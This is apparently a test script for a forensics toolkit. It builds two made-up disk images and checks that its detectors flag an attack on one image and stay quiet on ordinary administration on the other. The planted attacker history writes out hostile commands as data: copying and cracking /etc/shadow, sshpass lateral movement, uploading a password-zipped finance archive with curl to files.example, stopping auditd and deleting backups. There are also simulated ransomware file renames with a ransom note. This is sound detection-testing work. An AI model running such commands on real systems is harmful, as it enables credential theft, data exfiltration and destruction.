#!/usr/bin/env bash
# Event times, sign-in analysis, package trust, and collector 20 on two made-up disk images:
# one with an attack, one with ordinary administration that must stay quiet.
set -eu
cd "$(dirname "$0")/.."
export DFIR_SCRIPT_DIR="$PWD"
A=$(mktemp -d); trap 'rm -rf "$A"' EXIT
R="$A/bad"; Q="$A/quiet"
fail=0
is() { if [ "$2" = "$3" ]; then echo "  [PASS] $1"; else echo "  [FAIL] $1: expected '$2', got '$3'"; fail=1; fi; }

# --- times ---------------------------------------------------------------------
. Tools/lib_common.sh; . Tools/lib_detect.sh; set +eu
is "ISO time with offset"     1765000000 "$(log_epoch "$(TZ=Asia/Kolkata date -d @1765000000 +%Y-%m-%dT%H:%M:%S.123456%:z) host sshd[1]: x")"
is "syslog time, this year"   "$(date -d "$(date -d yesterday '+%Y-%m-%d') 05:14:20" +%s)" "$(log_epoch "$(LC_ALL=C date -d yesterday '+%b %e') 05:14:20 host sshd[1]: x")"
f=$(($(date +%s) + 20 * 86400)); is "syslog time never in the future" yes "$([ "$(log_epoch "$(LC_ALL=C date -d @$f '+%b %e %H:%M:%S') host x")" -lt "$(date +%s)" ] && echo yes)"
is "audit time"               1765000000 "$(log_epoch 'type=EXECVE msg=audit(1765000000.123:44): argc=1')"
is "no time in the line"      ""         "$(log_epoch 'hello world')"
_event_time "pid:$$"; is "start of this process is recent" yes "$([ $(($(date +%s) - $(date -d "$_EVT_ISO" +%s))) -lt 300 ] && echo yes)"
_event_time "file:/no/such/file"; is "missing file gives no time" "" "$_EVT_ISO$_EVT_KIND"
add_finding T-1 c s d true high '{}' T1 "at:1765000000"
is "finding carries its own time" 1 "$(printf '%s' "$_FINDINGS_BUF" | grep -c '"event_time":"2025-12-06T05:46:40Z","event_time_kind":"event"')"

# --- sign-ins -------------------------------------------------------------------
s=$({ for i in 1 2 3 4 5 6; do echo "Dec 18 05:0$i:00 h sshd[1]: Failed password for root from 198.51.100.9 port 1 ssh2"; done
      echo "Dec 18 05:07:00 h sshd[1]: Accepted password for root from 198.51.100.9 port 1 ssh2"
      echo "Dec 18 05:08:00 h useradd[2]: new user: name=svc_x, UID=1005, GID=1005"
      echo "Dec 18 06:00:00 h sshd[1]: Failed password for anna from 10.0.0.4 port 1 ssh2"
      echo "Dec 18 06:00:09 h sshd[1]: Accepted password for anna from 10.0.0.4 port 1 ssh2"
      echo "Dec 18 07:00:00 h sshd[1]: Accepted publickey for ben from 2001:db8::5 port 1 ssh2"
      echo "Dec 18 08:00:00 h sshd[1]: message repeated 9 times: [ Failed password for ben from 2001:db8::5 port 1 ssh2]"; } | read_signins)
is "guessed password found, once"          "BROKEN|198.51.100.9|6|root|password" "$(printf '%s\n' "$s" | grep BROKEN | cut -d'|' -f1-5)"
is "account made after it is marked"       "NEWUSER||1|svc_x" "$(printf '%s\n' "$s" | grep NEWUSER | cut -d'|' -f1-4)"
is "every sign-in listed, IPv6 too"        3 "$(printf '%s\n' "$s" | grep -c '^SIGNIN')"

# --- a file of a package is trusted only while unchanged ---------------------------
detect_distro >/dev/null 2>&1
if [ "$PKG_MGR" = dpkg ] && dpkg -S /etc/cron.daily/dpkg >/dev/null 2>&1; then
    is_pkg_clean /etc/cron.daily/dpkg && x=trusted || x=no; is "unchanged package file" trusted $x
fi
echo x > "$A/planted"; is_pkg_clean "$A/planted" && x=trusted || x=no; is "file without a package" no $x

# --- images -----------------------------------------------------------------------
for D in "$R" "$Q"; do
    mkdir -p "$D"/{etc,tmp,root,home/anna/.ssh,var/log/audit}
    printf 'root:x:0:0::/root:/bin/bash\nanna:x:1000:1000::/home/anna:/bin/bash\n' > "$D/etc/passwd"
    echo Etc/UTC > "$D/etc/timezone"
done
cat > "$R/root/.bash_history" <<'H'
#1765000100
cp /etc/shadow /tmp/.s
#1765000200
john /tmp/.s
#1765000300
sshpass -p Winter2026 ssh root@10.20.0.8
#1765000400
zip -r -P secret /tmp/f.zip /srv/finance
#1765000500
curl -T /tmp/f.zip https://files.example/up
#1765000600
systemctl stop auditd
#1765000700
rm -rf /srv/backup
H
printf 'root:$6$abc$def:19000:0:99999:7:::\n' > "$R/tmp/.shadow.bak"
echo 'Dec  6 05:40:00 h sudo:     anna : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow' > "$R/var/log/auth.log"
echo 'type=EXECVE msg=audit(1765000350.1:9): argc=4 a0="nmap" a1="-p" a2="445" a3="10.20.0.0/24"' > "$R/var/log/audit/audit.log"
n=0; for d in 1 2 3 4 5 6; do mkdir -p "$R/srv/share/d$d"; for e in docx xlsx pdf jpg csv; do for i in 1 2 3 4; do echo x > "$R/srv/share/d$d/f$i.$e.nilalock"; n=$((n+1)); done; done; echo pay > "$R/srv/share/d$d/READ_ME.txt"; done
# ordinary work
cat > "$Q/root/.bash_history" <<'H'
ls -la /etc/shadow
systemctl restart mysql
rm -rf /tmp/build
curl -fsSL https://example.com/a.deb -o a.deb
rsync -a /srv/www backup@10.0.0.9:/srv/
# cat /etc/shadow
ssh anna@10.0.0.7
tar czf site.tar.gz /srv/www
H
for d in 1 2 3 4 5 6; do mkdir -p "$Q/srv/app/d$d"; for i in $(seq 1 10); do for e in html json xml txt; do echo x > "$Q/srv/app/d$d/v$i.$e.twig"; echo x > "$Q/srv/app/d$d/v$i.$e.gz"; done; done; echo hi > "$Q/srv/app/d$d/README.txt"; done
run() { DFIR_ROOT="$1" timeout 100 bash Scripts/20_attack_patterns.sh --case T --investigator t --output "$2" > /dev/null 2> "$2.log" || { cat "$2.log"; exit 1; }; cat "$2"/attack_patterns_*.json; }
mkdir -p "$A/o1" "$A/o2"; B=$(run "$R" "$A/o1"); C=$(run "$Q" "$A/o2")
has() { if printf '%s' "$B" | grep -qE -- "$2"; then echo "  [PASS] $1"; else echo "  [FAIL] $1"; fail=1; fi; }
has "password theft: critical, first time, both accounts" '"event_time":"2025-12-06T05:48:20Z"[^}]*"severity":"critical","description":"Signs of password theft[^"]*(anna|root)[^"]*, (anna|root)'
has "moving on: tool from history and scan from the audit log" 'Signs of moving to other machines: [^"]*network scan'
has "data theft: packed and uploaded" 'Signs of data leaving this machine: [^"]*files packed with a password, upload tool used'
has "preparation with deleted backups is critical" '"severity":"critical","description":"Signs of preparing an attack'
has "mass encryption with its note" '"severity":"critical","description":"120 files of 5 kinds in 6 folders now end in .nilalock, with the note READ_ME.txt'
is  "ordinary administration stays quiet" 0 "$(printf '%s' "$C" | grep -o '"is_suspicious":true' | wc -l | tr -d ' ')"
printf '%s' "$C" | grep -o '"is_suspicious":true[^}]*' | cut -c1-300
# --- live state: file rights and saved networks --------------------------------------
mkdir -p "$A/bin" "$R/etc/NetworkManager/system-connections" "$R/home/anna/tool"
cp /bin/true "$R/home/anna/tool/python3"
printf '#!/bin/sh\nfor f in "$@"; do case "$f" in *anna/tool/python3) echo "$f cap_setuid=ep" ;; *ping) echo "$f cap_net_raw=ep" ;; esac; done\n' > "$A/bin/getcap"; chmod +x "$A/bin/getcap"
printf '[connection]\nid=Cafe\ntype=wifi\n[wifi-security]\npsk=NOT-A-REAL-PASSWORD\n' > "$R/etc/NetworkManager/system-connections/Cafe.nmconnection"
DFIR_ROOT="$R" PATH="$A/bin:$PATH" timeout 60 bash Scripts/21_live_state.sh --case T --investigator t --output "$A/o1" > /dev/null 2>&1
L=$(cat "$A"/o1/live_state_*.json)
is "program with root rights found, with its path" 1 "$(printf '%s' "$L" | grep -c 'without a password: /home/anna/tool/python3')"
is "saved network listed" 1 "$(printf '%s' "$L" | grep -c 'id=Cafe')"
is "its password is not saved" 0 "$(printf '%s' "$L" | grep -c 'NOT-A-REAL-PASSWORD')"
B="$B$L"

if printf '%s' "$B" | grep -qF "$A"; then echo "  [FAIL] image folder leaks into the evidence"; fail=1; fi
if command -v python3 > /dev/null; then for j in "$A"/o?/*.json; do python3 -c 'import json,sys; json.load(open(sys.argv[1]))' "$j"; done; fi
[ "$fail" = 0 ] && echo "attack patterns: OK"
exit "$fail"
